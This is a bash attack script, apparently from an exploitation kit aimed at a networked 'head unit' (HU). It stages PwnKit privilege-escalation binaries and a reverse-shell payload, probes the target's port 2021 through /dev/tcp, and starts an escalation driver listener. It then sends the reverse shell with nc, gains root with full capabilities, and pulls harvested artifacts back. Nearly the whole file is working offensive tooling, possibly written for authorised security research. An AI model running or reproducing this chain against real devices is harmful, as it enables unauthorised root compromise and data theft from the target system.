#!/bin/bash
# run-fullcaps.sh — ONE :2021 fire: pwnkit root -> pivot-fullcaps (systemd-run payload = FULL CAPS)
# -> proof/harvest -> bundle pull to ~/mbtk_artifacts/fc. HARVEST-ONLY (no HU writes).
# Proves full caps AND writes /var/opt/swmp/mbtk/fc/fc_caps.txt on the HU (needed by run-channel.sh).
set -u
KIT="$(cd "$(dirname "$0")/.." && pwd)"; . "$KIT/config.sh"
OUT="${FC_OUT:-$HOME/mbtk_artifacts/fc}"; mkdir -p "$OUT"
sudo ss -K dst "$HU" dport = "$GCF_PORT" 2>/dev/null
pkill -9 -f 'escalate[-]driver' 2>/dev/null; sudo fuser -k "${PORT}/tcp" >/dev/null 2>&1; sleep 2
cp -f "$BIN/pwnkit-gconv.so"        /tmp/pwnkit_gconv.so
cp -f "$BIN/pwnkit-launcher"        /tmp/pwnkit_static
cp -f "$PWN/escalate-driver.py"     /tmp/escalate-driver.py
cp -f "$PAYLOADS/reverse-shell.nonl" /tmp/reverse-shell.nonl
rm -f /tmp/pk_proof.txt /tmp/escalate.log
# presence check (no md5 gate — the binaries are rebuilt). Build them first if missing.
[ -s /tmp/pwnkit_gconv.so ] && [ -s /tmp/pwnkit_static ] || { echo "pwnkit binaries not staged -> build them: bash setup/pwnkit/src/build_pwnkit.sh; abort"; exit 1; }
[ -s "$PWN/payload-fullcaps.sh" ] || { echo "payload-fullcaps.sh missing/empty; abort"; exit 1; }
ok=0; for i in 1 2 3; do timeout 3 bash -c "echo > /dev/tcp/$HU/$GCF_PORT" 2>/dev/null && { echo "2021 OPEN"; ok=1; break; }; sleep 5; done
[ "$ok" = 1 ] || { echo "2021 REFUSED"; exit 1; }
cd /tmp && FC_OUT="$OUT" FC_P1_GO=0 \
  ROOT_FC="$PWN/pivot-fullcaps.sh" FC_PAYLOAD="$PWN/payload-fullcaps.sh" \
  setsid python3 -u /tmp/escalate-driver.py > /tmp/escalate.log 2>&1 < /dev/null &
# poll until the driver is actually listening on :$PORT (no blind sleep); cap ~10s
for i in $(seq 1 40); do ss -ltn 2>/dev/null | grep -q ":$PORT " && break; sleep 0.25; done
echo "listener up; firing reverse shell on :$GCF_PORT"
timeout 5 nc "$HU" "$GCF_PORT" < /tmp/reverse-shell.nonl >/dev/null 2>&1
sudo ss -K dst "$HU" dport = "$GCF_PORT" 2>/dev/null
# poll the driver log for a terminal marker; break the INSTANT it appears (cap ~300s)
for i in $(seq 1 150); do grep -qE "\[fc\] done|No callback|FC_BUNDLE_READY|bundle .*OK|MISMATCH" /tmp/escalate.log 2>/dev/null && break; sleep 2; done
echo "===== escalate.log ====="; cat /tmp/escalate.log 2>/dev/null
echo "(full caps confirmed if fc_caps.txt CapEff ~ 3fffffffff — see $OUT/)"
